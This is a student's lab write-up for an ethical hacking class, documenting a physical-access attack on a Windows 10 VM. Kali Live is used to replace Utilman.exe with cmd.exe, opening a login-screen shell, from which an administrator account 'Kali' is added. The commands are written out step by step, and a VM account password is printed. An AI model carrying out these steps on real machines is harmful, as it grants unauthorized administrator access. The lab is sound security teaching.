# Instructions From Class Lab

**Windows Virtual Machine Creation**

Download Windows 10 VM from:

https://drive.google.com/file/d/1gfnJ_xJF6-zX1_pN09Jwks-qNyJtEeLC/view?usp=sharing

**Open VMWare Workstation**

Click File-Open and Browse to the downloaded Windows 10 File

Select the Windows 10 OVA File and Open - it will take a bit to import. The password for champuser is `Ch@mpl@1n!22`

**Live CD/USB**

Download Kali Live Boot from https://www.kali.org/get-kali/#kali-platforms

From VMWare settings, choose your image as your CD/USB for the Windows Virtual Machine.

Start your Windows VM. As it is starting, press ‘F2’ in order to open BIOS settings.

Move to Boot tab and increase the ‘CD-ROM Drive’ to the top of the order.

Press ‘F10’ to save and exit.

Start your system as ‘Live system’.

**Deliverable-1: Screenshot of your Windows Machine starting with Kali Live.**

<img width="498" alt="image" src="https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/efcb946d-65c2-4d18-8220-5ece5004fe38">


# Changing Things with Physical Access

**Find the right command to list disks in Kali. It should give a result similar to this:**

         sudo fdisk -l

**Create a directory to mount your disk, and mount the right disk to this directory:**

        sudo mkdir /mnt/windows

        mount /dev/sda2 /mnt/windows

**Change your directory to the System32 directory, where all the OS files are stored:**

        cd /mnt/windows/Windows/System32

**Move Utilman.exe to another name**

        mv Utilman.exe Utilman.exe.bak

**Copy cmd.exe over to be Utilman.exe**

        cp cmd.exe Utilman.exe

# Utilizing Corrupted Files

Shut down VM and start as a regular Windows VM.

No need to sign in as Champuser - do this right from the log on screen

        Ctrl+U should open terminal 


**Deliverable-2: Screenshot of cmd on the login screen**

<img width="562" alt="image" src="https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/185cb642-f879-4448-8451-12f3b07fa55d">

Add a new user called “Kali”:

        net user Kali <password here> /add

Add this user as an Administrator:

        net localgroup administrators Kali /add

Restart the Windows VM to have the new account listed.

**Deliverable-3: Screenshot of the user “Kali” appearing on the login screen**

<img width="627" alt="image" src="https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/f045cabb-3610-47bc-a6ab-840434ca6c3d">

Start your Windows VM as “Kali Live” again and restore Utilman.exe

        shutdown /r /t 0

# Reflection

This lab was really fun and I enjoyed being able to get a better sense of physical access. I loved the aspect of using kali to alter the windows vm and be able to use the corrupted files in order to create a new user and gain access to a privileged windows user. Over all it was a great lab and I love to do more labs like these in the future. 